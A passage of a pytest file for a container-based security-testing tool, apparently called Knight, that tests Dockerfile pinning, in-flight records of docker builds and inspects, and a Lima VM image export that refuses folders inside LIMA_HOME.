    # zap-active carries the wrapper for ZAP's API scan: the same stage on its own ZAP base.
    assert _wrapper_stage_and_base(REPO / "containers/zap-active" / "Dockerfile")[0] == stage
    # re-identify carries it to be handed its binary: the same stage on its Python base.
    assert _wrapper_stage_and_base(REPO / "containers/re-identify" / "Dockerfile")[0] == stage
    # ghidra carries it for the same reason: the same stage on its Java base.
    assert _wrapper_stage_and_base(REPO / "containers/ghidra" / "Dockerfile")[0] == stage
    # rea carries it too, in the one place its npm step leaves to files of our own.
    assert _wrapper_stage_and_base(REPO / "containers/rea" / "Dockerfile")[0].replace("\nWORKDIR /opt/knight/src\n", "\nWORKDIR /src\n") == stage
    scout = (REPO / "docs" / "tools" / "scout.md").read_text()
    builder = next(line for line in scout.splitlines() if line.startswith("- **The wrapper's Go builder.**"))
    alpine = next(line for line in scout.splitlines() if line.startswith("- **Alpine packages.**"))
    for bullet in (builder, alpine):
        assert "`tests/live/images/wrapper-probe/Dockerfile`" in bullet, f"the raise step {bullet[:40]!r} does not name the wrapper probe's Dockerfile"
    assert "the eighteen `FROM` lines that [maintenance.md](../maintenance.md#refreshing-the-builder-digest) lists name one image" in builder
    # The page lists every one of them, counted from the files, and all name one image by its digest.
    page = (REPO / "docs" / "maintenance.md").read_text(encoding="utf-8")
    (listed,) = [line for line in page.splitlines() if line.startswith("One `golang` builder image, pinned by digest,")]
    files = [*sorted((REPO / "containers").glob("*/Dockerfile")), REPO / "tests/live/images/wrapper-probe/Dockerfile"]
    froms = [(f, line) for f in files for line in f.read_text(encoding="utf-8").splitlines() if line.startswith("FROM golang:")]
    assert len(froms) == 18 and "eighteen `FROM` lines" in listed and len({line.split(" AS ")[0] for _f, line in froms}) == 1
    assert not [f for f, _line in froms if f"`{f.relative_to(REPO).as_posix()}`" not in listed]
    assert "`containers/zap-active/Dockerfile`" in builder and "`containers/re-identify/Dockerfile`" in builder
    assert "`containers/ghidra/Dockerfile`" in builder and "`containers/rea/Dockerfile`" in builder


def test_re_identify_is_wrapped_and_its_entrypoint_stays_the_tool():
    """The wrapper hands re-identify its binary on standard input, so the
    folder is on WRAPPED and its last stage carries the wrapper, while the image's entrypoint stays the reader."""
    assert "re-identify" in images.WRAPPED
    folder = REPO / "containers/re-identify"
    last = re.split(r"(?m)^FROM ", (folder / "Dockerfile").read_text())[-1]
    lines = last.splitlines()
    assert "COPY --from=wrapper --chmod=0555 /out/knight-wrapper /usr/local/bin/knight-wrapper" in lines
    assert [line for line in lines if line.startswith("ENTRYPOINT")] == ['ENTRYPOINT ["/opt/knight/identify.py"]']
    assert not [line for line in lines if line.startswith("CMD")] and "USER 65534:65534" in lines
    # stage_wrapper refuses a wrapped folder that holds a wrapper tree of its own.
    assert not (folder / "wrapper").exists()


def _raised(folder: str) -> list[str]:
    """The packages a Dockerfile's last stage raises, each with its exact revision, in order."""
    last = (REPO / folder / "Dockerfile").read_text().rsplit("\nFROM ", 1)[-1].replace("\\\n", " ")
    lines = re.findall(r"(?m)^RUN apk add --no-cache --upgrade (.+)$", last)
    assert len(lines) == 1, f"{folder}/Dockerfile's last stage raises packages on {len(lines)} lines"
    return lines[0].split()


def test_the_wrapper_probe_raises_the_packages_its_base_carries_as_the_holder_and_the_guard_do():
    # All three images keep busybox on the same Alpine base. The probe's took the base as it came, so a scan found the 15
    # Critical and High flaws the holder's upgrade closes, and Dependabot does not watch this folder.
    raised = _raised("sandbox/holder")
    assert {p.split("=")[0] for p in raised} == {"libcrypto3", "libssl3", "zlib", "busybox", "busybox-binsh", "ssl_client"}
    assert _raised("tests/live/images/wrapper-probe") == raised
    assert [p for p in _raised("sandbox/guard") if not p.startswith("iptables=")] == raised
    scout = (REPO / "docs" / "tools" / "scout.md").read_text()
    alpine = next(line for line in scout.splitlines() if line.startswith("- **Alpine packages.**"))
    assert "raises the packages `sandbox/holder/Dockerfile` and `sandbox/guard/Dockerfile` raise" in alpine


# --- The docker build and the third-party image id inspect are named in flight -----------


def _unlabelled_then(build):
    """A docker stub: the label inspect finds no image, so the folder is built, and the build is `build(cmd, kw)`."""

    def run(cmd, **kw):
        if dockerargv.args(cmd)[:2] == ["image", "ls"]:
            # The tag is not there (images._labelled asks).
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")
        if dockerargv.sub(cmd) == "image":
            return subprocess.CompletedProcess(cmd, 1, stdout="", stderr="Error: No such image\n")
        assert dockerargv.sub(cmd) == "build"
        return build(cmd, kw)

    return run


@pytest.mark.usefixtures("threads_end_with_their_test")
def test_docker_build_is_named_in_flight_for_a_bound_thread_and_the_file_is_gone_after_a_timeout(tmp_path, monkeypatch):
    """Failed before its change: no file was written while docker build ran. On a bound thread the build is named
    `docker build` while it runs, beside the call's id and engagement; the file is gone once it returns, and gone
    after a build that timed out, whose ImageError text is unchanged."""
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    seen = []

    def built(cmd, kw):
        seen.append([(r["call_id"], r["engagement"], r["label"]) for r in observe.read().records])
        assert kw["timeout"] == images.BUILD_SECONDS
        return subprocess.CompletedProcess(cmd, 0, stdout="sha256:" + "c" * 64 + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", _unlabelled_then(built))
    with _bound():
        assert images.ready("canarybox", tmp_path, daemon=daemons.lanes()) == f"knight-canarybox:{full[:16]}"
    assert seen == [[(CALL_ID, "eng-1", "docker build")]]
    assert observe.read() == observe.Found([], 0)

    def hung(cmd, kw):
        seen.append([r["label"] for r in observe.read().records])
        raise subprocess.TimeoutExpired(cmd, kw["timeout"])

    monkeypatch.setattr(images.subprocess, "run", _unlabelled_then(hung))
    with _bound(), pytest.raises(images.ImageError) as caught:
        images.ready("canarybox", tmp_path, daemon=daemons.lanes())
    assert str(caught.value) == (f"building canarybox took longer than {images.BUILD_SECONDS} seconds; check network "
                                 "access to the base image registry, then run knight tools build")
    assert isinstance(caught.value.__cause__, subprocess.TimeoutExpired)
    assert seen[-1] == ["docker build"]
    assert observe.read() == observe.Found([], 0)
    assert list((paths.home() / "run" / "inflight").iterdir()) == []


def test_the_third_party_image_id_inspect_is_named_in_flight(monkeypatch):
    """Failed before its change: images.image_id, which a third-party tool's call and a call's image ids wait on, wrote
    no file. On a bound thread its inspect is named `docker image inspect` while it runs, and the file is gone after
    an answer, a daemon that has no such image, and a daemon that timed out, whose DaemonTimeout text is unchanged."""
    seen = []
    answers = iter([subprocess.CompletedProcess([], 0, stdout=IMAGE_ID + "\n", stderr=""),
                    subprocess.CompletedProcess([], 1, stdout="", stderr="Error: No such image: knight-x:1\n"),
                    None])

    def inspect(cmd, **kw):
        seen.append([(r["call_id"], r["label"]) for r in observe.read().records])
        if dockerargv.args(cmd)[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")  # the missing image's question
        assert dockerargv.args(cmd)[:4] == ["image", "inspect", "--format", "{{.Id}}"]
        answer = next(answers)
        if answer is None:
            raise subprocess.TimeoutExpired(cmd, kw["timeout"])
        return answer

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", inspect)
    daemon = daemons.lanes()
    with _bound():
        assert images.image_id("knight-x:1", daemon=daemon) == IMAGE_ID
        assert observe.read() == observe.Found([], 0)
        assert images.image_id("knight-x:1", daemon=daemon) is None
        assert observe.read() == observe.Found([], 0)
        with pytest.raises(daemons.DaemonTimeout) as caught:
            images.image_id("knight-x:1", daemon=daemon)
    assert str(caught.value) == (f"the Docker daemon {daemon.name} at {daemon.host} did not give the id of knight-x:1 in "
                                 f"{daemons.INSPECT_SECONDS} seconds; check that the Docker daemon answers, then run "
                                 "knight doctor")
    # The missing image's image ls keeps the step's word in flight, as _labelled's does.
    assert seen == [[(CALL_ID, "docker image inspect")]] * 4
    assert observe.read() == observe.Found([], 0)


def test_an_unbound_thread_writes_no_file_for_the_build(tmp_path, monkeypatch):
    """A build and an image id asked on a thread with no call bound (knight tools build, knight tools install, knight
    doctor) write nothing under run/inflight and make no run folder."""
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    built = []

    def build(cmd, kw):
        built.append(dockerargv.sub(cmd))
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", _unlabelled_then(build))
    monkeypatch.setattr(paths, "replace_volatile", lambda *a: pytest.fail("an unbound build wrote an in-flight file"))
    assert images.ready("canarybox", tmp_path, daemon=daemons.lanes()) == f"knight-canarybox:{full[:16]}"
    assert built == ["build"]
    assert images.image_id("knight-x:1", daemon=daemons.lanes()) is None
    assert not (paths.home() / "run").exists()


def test_the_build_file_holds_no_argument_target_or_path(tmp_path, monkeypatch):
    """The file a build names holds the keys of observe.KEYS and nothing of the build: no argument, tag, label,
    folder name, copy path, hash or daemon address."""
    _canary_box(tmp_path)
    full = images.source_sha256("canarybox", tmp_path)
    raw = []

    def build(cmd, kw):
        raw.append(((paths.home() / "run" / "inflight" / f"{CALL_ID}.json").read_bytes(), list(cmd)))
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", _unlabelled_then(build))
    with _bound("canary-engagement"):
        images.ready("canarybox", tmp_path, daemon=daemons.lanes())
    [(written, argv)] = raw
    record = json.loads(written)
    assert set(record) == set(observe.KEYS) and record["label"] == "docker build"
    assert record["engagement"] == "canary-engagement"
    words = {"canarybox", full, full[:16], "knight.src", "-q", "build-", str(tmp_path), daemons.lanes().host}
    words |= {part for part in argv if part not in ("build", "docker")}
    for word in words:
        assert word.encode() not in written, word


def test_the_build_and_the_image_id_inspect_keep_their_options_inside_the_wrapper(tmp_path, monkeypatch):
    """On a bound thread the build and the image id inspect run with the options they had before they were named in
    flight: output captured as text, no check of the exit code, their own time limits, and errors replaced in the
    inspect's output."""
    _canary_box(tmp_path)
    seen = {}

    def build(cmd, kw):
        seen["build"] = kw
        return subprocess.CompletedProcess(cmd, 0, stdout="", stderr="")

    def inspect(cmd, **kw):
        seen["inspect"] = kw
        return subprocess.CompletedProcess(cmd, 0, stdout=IMAGE_ID + "\n", stderr="")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", _unlabelled_then(build))
    with _bound():
        images.ready("canarybox", tmp_path, daemon=daemons.lanes())
    monkeypatch.setattr(images.subprocess, "run", inspect)
    with _bound():
        assert images.image_id("knight-x:1", daemon=daemons.lanes()) == IMAGE_ID
    # Here the build runs through the conftest stand-in (_builds_through_run), which keeps the real runner's session and
    # replaced errors; test_a_build_is_started_with_popen_in_a_session_of_its_own_and_read_with_errors_replaced pins
    # the real one. The build runs in a session of its own, so a cut kills its whole group, and reads its
    # output with errors replaced.
    assert {k: v for k, v in seen["build"].items() if k != "env"} == {
        "capture_output": True, "text": True, "errors": "replace", "timeout": images.BUILD_SECONDS, "check": False,
        "start_new_session": True}
    assert {k: v for k, v in seen["inspect"].items() if k != "env"} == {
        "capture_output": True, "text": True, "errors": "replace", "timeout": daemons.INSPECT_SECONDS, "check": False}
    assert set(seen["build"]) - {"start_new_session"} == set(seen["inspect"]) == {"capture_output", "text", "errors", "timeout",
                                                                                   "check", "env"}


# --- The images knight-net loads, exported from the lanes daemon ---------------------
# Both tests below failed before their change: images.py had no net_images and no export_net, and knight net took no
# images export.

def _net_profile_images():
    """What the profiles name, read straight from the files: each web profile's image, each identity exploit class
    profile's, and the resolver's."""
    named = []
    identity = [p for p in sorted((REPO / "profiles" / "identity").glob("*.yaml")) if yaml.safe_load(p.read_text())["class"] == "exploit"]
    for path in sorted((REPO / "profiles" / "web").glob("*.yaml")) + identity + [REPO / "profiles" / "scout" / "nmap.yaml"]:
        doc = yaml.safe_load(path.read_text())
        named.append(("build", doc["build"]) if "build" in doc else ("image", doc["image"]))
    return named


def test_the_net_image_list_is_every_web_profiles_image_the_guard_and_the_resolver(monkeypatch):
    monkeypatch.setenv(images.NET_LAB_SWITCH, "1")  # the lab page joins under the lab tests' switch
    listed = images.net_images()
    assert len(listed) == len(set(listed))
    # The recording relay's image too, since api-map's browser profile maps pages and runs behind it (17B's W1a).
    # The bot check page too, once a profile names a disguised parser, for the crawl's live proof.
    assert set(listed) == {*_net_profile_images(), ("build", "proxy"), ("build", "guard"), ("build", "holder"), ("lab", "botcheck")}
    # The debut web tools, the replay that confirms a finding, nmap that resolves a lab name, the egress guard, and the
    # out-of-memory (OOM) holder (OOM-FC) every call that carries an id runs its tool under.
    assert {name for kind, name in listed if kind == "build"} >= {"zap", "crawler", "replay", "nmap", "guard"}
    # No scout or osint image reaches knight-net: only web calls and identity exploit calls run there.
    assert not {name for _, name in listed} & {"naabu", "osint"}
    # jwt_tool's live profile runs on knight-net alone, so its image is loaded
    # there. Failed before: the list read profiles/web alone.
    assert ("build", "jwt_tool") in listed


def _lanes_holds(monkeypatch, names, saved):
    """The lanes daemon holding each repository folder's image under its tag and label, with an id of its own;
    `docker save` writes a tar naming the image to the path it is given. Returns tag -> image id."""
    full = {images.tag(n): images.source_sha256(n) for n in names}
    ids = {tag: fakebackend.fake_image_id(f"{tag.split(':')[0]}:fake") for tag in full}
    # The lab page the export builds on the lanes daemon with plain docker build.
    labs = {images.lab_ref(n): fakebackend.fake_image_id(f"knight-lab-{n}:fake") for kind, n in images.net_images() if kind == "lab"}
    ids |= labs

    def fake(cmd, **kw):
        args = dockerargv.args(cmd)
        host = dockerargv.split(cmd)[0][1:]
        assert host == ["--host", "unix:///knight-test/docker.sock"], f"docker {args} ran off the lanes daemon"
        assert kw.get("timeout"), f"docker {args} has no time limit"
        if args[:2] == ["build", "--tag"] and args[2] in labs:
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if args[:2] == ["image", "ls"]:
            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"] and args[3] == "{{.Id}}":
            return subprocess.CompletedProcess(cmd, 0, ids[args[4]] + "\n", "")
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 0, full[args[4]] + "\n", "")
        if args[:2] == ["save", "--output"]:
            Path(args[2]).write_bytes(f"tar of {args[3]}\n".encode())
            saved.append(args[3])
            return subprocess.CompletedProcess(cmd, 0, "", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)
    return ids


# What sandbox/vm/knight-net.sh load accepts of one manifest line, as its own checks read it.
NET_MANIFEST_LINE = re.compile(r"(?P<sha>[0-9a-f]{64})  (?P<file>[A-Za-z0-9][A-Za-z0-9._-]*\.tar)  (?P<id>sha256:[0-9a-f]{64})")


def test_export_writes_one_manifest_line_per_tar_with_its_sha256_and_image_id(tmp_path, monkeypatch, capsys):
    from knight import cli

    _lima_home(monkeypatch, tmp_path)
    names = [name for kind, name in images.net_images() if kind == "build"]
    saved = []
    ids = _lanes_holds(monkeypatch, names, saved)
    fakebackend.installed()
    fakebackend.answered()
    assert cli.main(["net", "images", "export"]) == 0
    # Beside LIMA_HOME, never in it.
    folder = tmp_path / "knight-net-images"
    assert list((tmp_path / "vms").iterdir()) == []
    assert f"{folder / 'manifest'}" in capsys.readouterr().out
    assert sorted(saved) == sorted(ids)
    lines = (folder / "manifest").read_text().splitlines()
    assert len(lines) == len(names) + len([1 for kind, _ in images.net_images() if kind == "lab"])
    by_tag = {}
    for line in lines:
        m = NET_MANIFEST_LINE.fullmatch(line)
        assert m, f"sandbox/vm/knight-net.sh load would refuse {line!r}"
        tar = folder / m["file"]
        assert tar.is_file() and not tar.is_symlink()
        assert hashlib.sha256(tar.read_bytes()).hexdigest() == m["sha"]
        tag = tar.read_text().removeprefix("tar of ").strip()
        assert m["id"] == ids[tag]
        by_tag[tag] = m["file"]
    assert set(by_tag) == set(ids)
    # Doctor's net images row maps each tar back to the image a call runs, asking no daemon, and the
    # map is the one the export wrote. Failed before its change: images.py had no net_refs.
    assert {file: tag for tag, file in by_tag.items()} == images.net_refs()
    # Owner only: the folder, the manifest and every tar, and nothing half written is left beside them.
    assert (folder.stat().st_mode & 0o777) == 0o700
    assert all((p.stat().st_mode & 0o077) == 0 for p in folder.iterdir())
    assert sorted(p.name for p in folder.iterdir()) == sorted(["manifest", *by_tag.values()])
    # --to names another folder.
    other = tmp_path / "elsewhere"
    assert cli.main(["net", "images", "export", "--to", str(other)]) == 0
    assert (other / "manifest").read_text().splitlines() == lines


def test_export_refuses_an_uninstalled_tool_and_writes_no_manifest(tmp_path, monkeypatch, capsys):
    from knight import cli

    _lima_home(monkeypatch, tmp_path)
    names = [name for kind, name in images.net_images() if kind == "build"]
    saved = []
    _lanes_holds(monkeypatch, names, saved)
    fakebackend.installed()
    fakebackend.answered()
    fakebackend.uninstalled("zap")
    with pytest.raises(images.NotInstalled):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())
    assert not (tmp_path / "out" / "manifest").exists()
    assert cli.main(["net", "images", "export", "--to", str(tmp_path / "out")]) == 2
    assert "knight tools install" in capsys.readouterr().err


@pytest.mark.parametrize("answer", [None, False], ids=["never-asked", "said-no"])
def test_export_refuses_playwrights_second_image_with_no_yes_and_writes_no_manifest(tmp_path, monkeypatch, capsys, answer):
    # Every tool's row is there, and the export still builds and saves nothing of containers/browser-signin/. Failed
    # before: it was built and saved as a folder of Knight's own.
    from knight import cli

    _lima_home(monkeypatch, tmp_path)
    saved = []
    _lanes_holds(monkeypatch, [name for kind, name in images.net_images() if kind == "build"], saved)
    fakebackend.installed()
    if answer is not None:
        fakebackend.answered(answer)
    with pytest.raises(images.NotInstalled, match=r"^tool_not_installed: build folder browser-signin, playwright's second image, "):
        images.export_net(tmp_path / "out", daemon=daemons.lanes())
    assert saved == [] and not (tmp_path / "out" / "manifest").exists()
    assert cli.main(["net", "images", "export", "--to", str(tmp_path / "out")]) == 2
    assert "knight tools install" in capsys.readouterr().err


def test_export_runs_on_the_lanes_daemon_only(tmp_path, monkeypatch):
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    for daemon in (daemons.Daemon("knight-net", NET_DAEMON), daemons.Daemon("knight-re", RE_DAEMON)):
        with pytest.raises(images.ImageError, match=rf"^knight net images export runs on the lanes daemon only, not {daemon.name}"):
            images.export_net(tmp_path / "out", daemon=daemon)
    assert not (tmp_path / "out").exists()


# --- Mutation coverage for the net image helpers and export_net --------------------------------
# Each test below pins behaviour a surviving mutant changed; none needs a real Docker daemon.


PINNED = "registry.example/app@sha256:" + "a" * 64


def test_installing_on_knight_net_refuses_before_reading_the_folder(tmp_path):
    # 273: an install on knight-net is refused by name, before the folder is hashed.
    net = daemons.Daemon("knight-net", NET_DAEMON)
    with pytest.raises(images.ImageError, match=r"box was not built there"):
        images.ready("box", tmp_path, daemon=net, installing=True)


def test_net_row_is_frozen():
    # 706: a manifest row is immutable.
    row = images.NetRow(sha256="a" * 64, file="x.tar", image="img", image_id="sha256:" + "b" * 64)
    with pytest.raises(dataclasses.FrozenInstanceError):
        row.sha256 = "c" * 64


@pytest.mark.parametrize("image", ["///", "...", "@@@", ""])
def test_net_file_refuses_an_image_with_no_usable_name(image):
    # 754: a reference that cannot become a valid tar file name is refused.
    with pytest.raises(images.ImageError, match=r"no tar file name can be made"):
        images._net_file(image)


def test_net_refs_refuses_an_untrusted_lock(monkeypatch):
    # 776: a build folder whose machine lock cannot be trusted refuses with NotInstalled.
    monkeypatch.setattr(images, "net_images", lambda root=None, lab=None: [("build", "nmap")])

    def untrusted(name, root=None):
        raise supply.LockError("the machine lock is not owner-only")

    monkeypatch.setattr(images.supply, "effective_lock", untrusted)
    with pytest.raises(images.NotInstalled):
        images.net_refs()


def test_net_refs_keeps_a_pinned_image_as_itself(monkeypatch):
    # 779: a pinned image is recorded by its own reference.
    monkeypatch.setattr(images, "net_images", lambda root=None, lab=None: [("image", PINNED)])
    assert images.net_refs() == {images._net_file(PINNED): PINNED}


def test_read_net_manifest_refuses_a_file_it_cannot_decode(tmp_path):
    # 793: a manifest that is not valid UTF-8 is a readable-error.
    folder = tmp_path / "images"
    folder.mkdir(parents=True)
    (folder / "manifest").write_bytes(b"\xff\xfe not utf8\n")
    with pytest.raises(images.ImageError, match=r"cannot read .*manifest"):
        images.read_net_manifest(folder)


@pytest.mark.parametrize(("line", "match"), [
    # A bad first field, with a valid tar and id: the quoted line proves the message is the line, not a fallback.
    (f"xyzbad  knight-zap-1.tar  sha256:{'b' * 64}", r"holds a line sandbox/vm/knight-net\.sh build refuses: .*xyzbad"),
    # A bad tar name, with a valid digest and id.
    (f"{'a' * 64}  bad*tar  sha256:{'b' * 64}", r"holds a line sandbox/vm/knight-net\.sh build refuses:"),
])
def test_read_net_manifest_refuses_a_malformed_line(tmp_path, line, match):
    # 797, 798, 799: a line that is not "<sha>  <tar>  <id>" is refused, quoting the line.
    folder = tmp_path / "images"
    folder.mkdir(parents=True)
    (folder / "manifest").write_text(line + "\n")
    with pytest.raises(images.ImageError, match=match):
        images.read_net_manifest(folder)


def test_read_net_manifest_refuses_an_empty_manifest(tmp_path):
    # 802: a manifest with no lines names no image.
    folder = tmp_path / "images"
    folder.mkdir(parents=True)
    (folder / "manifest").write_text("")
    with pytest.raises(images.ImageError, match=r"names no image"):
        images.read_net_manifest(folder)


def _lima_home(monkeypatch, tmp_path) -> Path:
    """LIMA_HOME at tmp_path/vms, made, since the export refuses every folder while it cannot read LIMA_HOME."""
    home = tmp_path / "vms"
    home.mkdir(exist_ok=True)
    monkeypatch.setenv("LIMA_HOME", str(home))
    return home


def _export_one(monkeypatch, tmp_path, run, image_id=lambda ref, *, daemon: IMAGE_ID):
    """export_net driven over a single pinned image, with `run` the only docker command and `image_id` faked."""
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "net_images", lambda root=None: [("image", PINNED)])
    monkeypatch.setattr(images, "image_id", image_id)
    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", run)


def test_export_defaults_to_the_net_images_folder(tmp_path, monkeypatch):
    # 821: with no folder given, export writes under the default net images folder.
    _lima_home(monkeypatch, tmp_path)
    monkeypatch.setattr(images, "net_images", lambda root=None: [])
    assert images.export_net(daemon=daemons.lanes()) == []
    assert (images.net_images_folder() / images.NET_MANIFEST).exists()
    assert (tmp_path / "knight-net-images" / images.NET_MANIFEST).exists()


# --- the export folder sits beside LIMA_HOME -----------------------------------------------------
# Lima reads every folder under LIMA_HOME as an instance, so the export folder there listed as a broken one. Each test
# below failed before its change: the folder was LIMA_HOME/knight-net-images, as given, and nothing was refused.

def test_the_net_images_folder_sits_beside_the_resolved_lima_home(tmp_path, monkeypatch):
    real = tmp_path / "volume" / "vms"
    real.mkdir(parents=True)
    (tmp_path / "links").mkdir()
    link = tmp_path / "links" / "vms"
    link.symlink_to(real)
    monkeypatch.setenv("LIMA_HOME", str(link))
    folder = images.net_images_folder()
    assert folder == real.resolve().parent / "knight-net-images"
    assert not folder.is_relative_to(real.resolve()) and not folder.is_relative_to(link)
    with pytest.raises(images.ImageError, match=re.escape(str(folder / images.NET_MANIFEST)) + " is missing"):
        images.read_net_manifest()


def test_the_net_images_folder_is_refused_when_lima_homes_parent_is_missing(tmp_path, monkeypatch):
    monkeypatch.setenv("LIMA_HOME", str(tmp_path / "closed" / "vms"))
    folder = tmp_path.resolve() / "closed" / "knight-net-images"
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(folder))} is refused: cannot read LIMA_HOME's parent "):
        images.net_images_folder()


def _bad_parent(lima_home: str) -> str:
    """The folder a LIMA_HOME whose parent is / or another user's would give, and skip as root, who owns /usr."""
    if lima_home != "/usr" and os.geteuid() == 0:
        pytest.skip("root owns /usr")
    return str(Path(lima_home).resolve().parent / "knight-net-images")


@pytest.mark.parametrize(("lima_home", "reason"), [("/usr", "is /, the top of the disk"), ("/usr/bin", "is not yours")])
def test_export_and_the_manifest_read_refuse_a_lima_home_whose_parent_is_the_top_of_the_disk_or_not_yours(
        tmp_path, monkeypatch, capsys, lima_home, reason):
    from knight import cli

    folder = _bad_parent(lima_home)
    monkeypatch.setenv("LIMA_HOME", lima_home)
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    with pytest.raises(images.ImageError, match=rf"^{re.escape(folder)} is refused: LIMA_HOME's parent .*{reason}"):
        images.net_images_folder()
    with pytest.raises(images.ImageError, match=rf"^{re.escape(folder)} is refused: "):
        images.export_net(daemon=daemons.lanes())
    with pytest.raises(images.ImageError, match=rf"^{re.escape(folder)} is refused: "):
        images.read_net_manifest()
    assert cli.main(["net", "images", "export"]) == 2
    assert f"refuse: {folder} is refused: " in capsys.readouterr().err
    assert not Path(folder).exists()


@pytest.mark.parametrize("inside", ["", "knight-net-images", "knight-net/deeper", "../vms/out"])
def test_export_refuses_a_folder_inside_lima_home(tmp_path, monkeypatch, capsys, inside):
    from knight import cli

    home = tmp_path / "vms"
    home.mkdir()
    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    to = home / inside if inside else home
    with pytest.raises(images.ImageError, match=r" is inside LIMA_HOME .*, where Lima reads every folder as an instance; "):
        images.export_net(to, daemon=daemons.lanes())
    assert cli.main(["net", "images", "export", "--to", str(to)]) == 2
    assert "is inside LIMA_HOME" in capsys.readouterr().err
    assert list(home.iterdir()) == []


def test_export_refuses_a_link_that_leads_inside_lima_home(tmp_path, monkeypatch):
    home = tmp_path / "vms"
    home.mkdir()
    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    link = tmp_path / "peek"
    link.symlink_to(home)
    with pytest.raises(images.ImageError, match=r" is inside LIMA_HOME "):
        images.export_net(link / "knight-net-images", daemon=daemons.lanes())
    assert list(home.iterdir()) == []


# The refusal compared path text, so on the Mac a spelling of LIMA_HOME that resolving does not undo,
# such as /Volumes/cyberlab/VMS on a disk that folds case or a path through the /System/Volumes/Data firmlink, passed
# it. It now compares each existing folder on the way with LIMA_HOME on the disk. Both tests below that run here failed
# before that change: the export went on to read the profiles.

@pytest.mark.parametrize("inside", ["", "knight-net-images", "knight-net-images/deeper"])
def test_export_refuses_a_second_path_to_lima_home_that_its_text_does_not_show(tmp_path, monkeypatch, inside):
    home = tmp_path / "vms"
    home.mkdir()
    # A folder the disk reports as LIMA_HOME itself, as a firmlink or a bind shows it, under a name of its own.
    alias = tmp_path / "data" / "vms"
    alias.mkdir(parents=True)
    real_stat = os.stat

    def stat(path, *args, **kw):
        if isinstance(path, (str, os.PathLike)) and Path(path) == alias:
            return real_stat(home, *args, **kw)
        return real_stat(path, *args, **kw)

    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    monkeypatch.setattr(os, "stat", stat)
    to = alias / inside if inside else alias
    with pytest.raises(images.ImageError, match=rf"^{re.escape(str(to))} is inside LIMA_HOME {re.escape(str(home.resolve()))}, "):
        images.export_net(to, daemon=daemons.lanes())
    assert list(alias.iterdir()) == [] and list(home.iterdir()) == []


def test_export_refuses_lima_home_spelled_in_another_case_on_a_disk_that_folds_case(tmp_path, monkeypatch):
    home = tmp_path / "vms"
    home.mkdir()
    if not (tmp_path / "VMS").exists():
        pytest.skip("this disk tells VMS from vms, as the Mac's CyberLab volume does not")
    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    with pytest.raises(images.ImageError, match=r" is inside LIMA_HOME "):
        images.export_net(tmp_path / "VMS" / "knight-net-images", daemon=daemons.lanes())
    assert list(home.iterdir()) == []


def test_export_takes_a_folder_beside_lima_home_that_the_disk_shows_apart(tmp_path, monkeypatch):
    # The disk check refuses only LIMA_HOME itself: a folder beside it, whose own parent is LIMA_HOME's, is taken.
    home = tmp_path / "vms"
    home.mkdir()
    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: [])
    assert images.export_net(tmp_path / "beside", daemon=daemons.lanes()) == []
    assert (tmp_path / "beside" / images.NET_MANIFEST).exists()


# The disk check took any --to when LIMA_HOME could not be read, so on a disk that folds
# case a --to that is LIMA_HOME in another case passed it whenever the volume's folder was out of reach; and it ran once,
# before the folder was made, so a parent swapped for a link into LIMA_HOME afterwards took the export. Both tests below
# failed before their change: the first export read the profiles, and the second wrote its manifest inside LIMA_HOME.

def test_export_refuses_a_to_when_lima_home_cannot_be_read(tmp_path, monkeypatch, capsys):
    from knight import cli

    home = tmp_path / "vms"
    monkeypatch.setenv("LIMA_HOME", str(home))
    monkeypatch.setattr(images, "net_images", lambda root=None: pytest.fail("the export read the profiles"))
    monkeypatch.setattr(images.subprocess, "run", lambda cmd, **kw: pytest.fail(f"docker {dockerargv.sub(cmd)} ran"))
    # LIMA_HOME in another case: one folder on the Mac's volume, which folds case, and two names here.
